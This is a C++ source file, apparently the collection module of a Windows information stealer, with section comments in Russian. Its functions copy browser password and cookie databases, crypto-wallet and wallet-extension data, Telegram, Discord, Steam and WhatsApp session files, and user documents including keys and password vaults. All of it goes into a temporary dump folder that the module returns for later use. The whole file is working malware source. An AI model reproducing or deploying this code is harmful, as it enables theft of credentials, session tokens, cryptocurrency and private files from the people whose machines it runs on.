#include <versionhelpers.h>
#include "collectors.h"
#include "utils.h"
#include <windows.h>
#include <shlobj.h>
#include <filesystem>
#include <fstream>
#include <sstream>
#include <vector>

namespace fs = std::filesystem;

static void CopyFileSafe(const fs::path& src, const fs::path& dst) {
    std::error_code ec;
    fs::create_directories(dst.parent_path(), ec);
    fs::copy_file(src, dst, fs::copy_options::overwrite_existing, ec);
}

static void WriteText(const fs::path& p, const std::string& s) {
    std::error_code ec;
    fs::create_directories(p.parent_path(), ec);
    std::ofstream f(p, std::ios::binary);
    f << s;
}

// --- Браузеры ---
static void CollectBrowsers(const fs::path& out) {
    std::wstring local = GetAppData(true);
    std::vector<std::pair<std::wstring, std::wstring>> paths = {
        { L"Chrome",  local + L"\\Google\\Chrome\\User Data" },
        { L"Edge",    local + L"\\Microsoft\\Edge\\User Data" },
        { L"Brave",   local + L"\\BraveSoftware\\Brave-Browser\\User Data" },
        { L"Opera",   GetAppData(false) + L"\\Opera Software\\Opera Stable" },
        { L"Firefox", GetAppData(false) + L"\\Mozilla\\Firefox\\Profiles" },
    };

    for (auto& [name, path] : paths) {
        std::error_code ec;
        if (!fs::exists(path, ec)) continue;

        for (auto& e : fs::recursive_directory_iterator(path, ec)) {
            if (ec) break;
            auto fname = e.path().filename().wstring();
            if (fname == L"Login Data" || fname == L"Cookies" ||
                fname == L"Web Data" || fname == L"History" ||
                fname == L"Local State" || fname == L"logins.json" ||
                fname == L"key4.db" || fname == L"places.sqlite" ||
                fname == L"cookies.sqlite") {
                auto dst = out / name / e.path().filename();
                if (fs::exists(dst, ec)) {
                    dst += L"_" + std::to_wstring(e.path().parent_path().filename().size());
                }
                CopyFileSafe(e.path(), dst);
            }
        }
    }
}

// --- Крипто-кошельки ---
static void CollectCrypto(const fs::path& out) {
    std::wstring appdata = GetAppData(false);
    std::wstring local = GetAppData(true);

    std::vector<fs::path> dirs = {
        fs::path(appdata) / L"Exodus",
        fs::path(appdata) / L"Electrum",
        fs::path(appdata) / L"Atomic",
        fs::path(appdata) / L"Binance",
        fs::path(local)   / L"Google" / L"Chrome" / L"User Data" / L"Default" / L"Local Extension Settings",
        fs::path(local)   / L"BraveSoftware" / L"Brave-Browser" / L"User Data" / L"Default" / L"Local Extension Settings",
    };

    for (auto& d : dirs) {
        std::error_code ec;
        if (!fs::exists(d, ec)) continue;
        auto rel = d.filename().wstring();
        for (auto& e : fs::recursive_directory_iterator(d, ec)) {
            if (ec) break;
            if (!e.is_regular_file()) continue;
            auto ext = e.path().extension().wstring();
            if (ext == L".json" || ext == L".dat" || ext == L".ldb" || ext == L".log") {
                auto dst = out / L"crypto" / rel / e.path().filename();
                CopyFileSafe(e.path(), dst);
            }
        }
    }
}

// --- Мессенджеры ---
static void CollectMessengers(const fs::path& out) {
    std::wstring appdata = GetAppData(false);
    std::wstring local = GetAppData(true);

    // Telegram Desktop
    {
        fs::path t = fs::path(appdata) / L"Telegram Desktop" / L"tdata";
        std::error_code ec;
        if (fs::exists(t, ec)) {
            for (auto& e : fs::recursive_directory_iterator(t, ec)) {
                if (ec) break;
                if (!e.is_regular_file()) continue;
                auto dst = out / L"telegram" / fs::relative(e.path(), t);
                CopyFileSafe(e.path(), dst);
            }
        }
    }

    // Discord
    {
        fs::path d = fs::path(appdata) / L"discord" / L"Local Storage" / L"leveldb";
        std::error_code ec;
        if (fs::exists(d, ec)) {
            for (auto& e : fs::directory_iterator(d, ec)) {
                if (ec) break;
                if (!e.is_regular_file()) continue;
                auto dst = out / L"discord" / e.path().filename();
                CopyFileSafe(e.path(), dst);
            }
        }
    }

    // Steam
    {
        fs::path s = L"C:\\Program Files (x86)\\Steam\\config";
        std::error_code ec;
        if (fs::exists(s, ec)) {
            for (auto& e : fs::directory_iterator(s, ec)) {
                if (ec) break;
                if (!e.is_regular_file()) continue;
                auto ext = e.path().extension().wstring();
                if (ext == L".vdf" || ext == L".ssfn") {
                    auto dst = out / L"steam" / e.path().filename();
                    CopyFileSafe(e.path(), dst);
                }
            }
        }
    }

    // WhatsApp Desktop
    {
        fs::path w = fs::path(local) / L"Packages";
        std::error_code ec;
        if (fs::exists(w, ec)) {
            for (auto& e : fs::directory_iterator(w, ec)) {
                if (ec) break;
                auto n = e.path().filename().wstring();
                if (n.find(L"WhatsApp") != std::wstring::npos) {
                    auto dst = out / L"whatsapp" / n;
                    for (auto& f : fs::recursive_directory_iterator(e.path(), ec)) {
                        if (ec) break;
                        if (!f.is_regular_file()) continue;
                        CopyFileSafe(f.path(), dst / fs::relative(f.path(), e.path()));
                    }
                }
            }
        }
    }
}

// --- Система ---
static void CollectSystem(const fs::path& out) {
    std::ostringstream ss;
    ss << "OS: " << (IsWindows10OrGreater() ? "10+" : "older") << "\n";
    ss << "User: " << WideToUtf8(GetUserProfile()) << "\n";
    ss << "Temp: " << WideToUtf8(GetTempPathW_()) << "\n";
    WriteText(out / L"system.txt", ss.str());
}

// --- Файлы ---
static void CollectFiles(const fs::path& out, int maxCount, int maxSizeKB) {
    std::wstring profile = GetUserProfile();
    std::vector<fs::path> dirs = {
        fs::path(profile) / L"Desktop",
        fs::path(profile) / L"Documents",
        fs::path(profile) / L"Downloads",
    };
    std::vector<std::wstring> exts = {
        L".txt", L".doc", L".docx", L".pdf", L".png", L".jpg",
        L".key", L".pem", L".kdbx", L".sql", L".csv", L".json"
    };

    int count = 0;
    for (auto& d : dirs) {
        std::error_code ec;
        if (!fs::exists(d, ec)) continue;
        for (auto& e : fs::recursive_directory_iterator(d, ec)) {
            if (ec || count >= maxCount) break;
            if (!e.is_regular_file()) continue;
            auto ext = e.path().extension().wstring();
            bool ok = false;
            for (auto& x : exts) if (ext == x) { ok = true; break; }
            if (!ok) continue;
            auto sz = e.file_size();
            if (sz > (uintmax_t)maxSizeKB * 1024) continue;
            auto dst = out / L"files" / d.filename() / e.path().filename();
            CopyFileSafe(e.path(), dst);
            count++;
        }
    }
}

// --- main collector ---
DumpResult CollectAll() {
    DumpResult r;
    std::wstring tmp = GetTempPathW_() + L"dmp_" + std::to_wstring(GetTickCount64());
    r.rootDir = tmp;

    fs::path root(tmp);
    fs::create_directories(root);

    CollectBrowsers(root / L"passwords");
    CollectCrypto(root / L"crypto");
    CollectMessengers(root / L"messengers");
    CollectSystem(root);
    CollectFiles(root, 200, 10 * 1024);

    for (auto& e : fs::recursive_directory_iterator(root))
        if (e.is_regular_file()) r.files.push_back(e.path().wstring());

    return r;
}
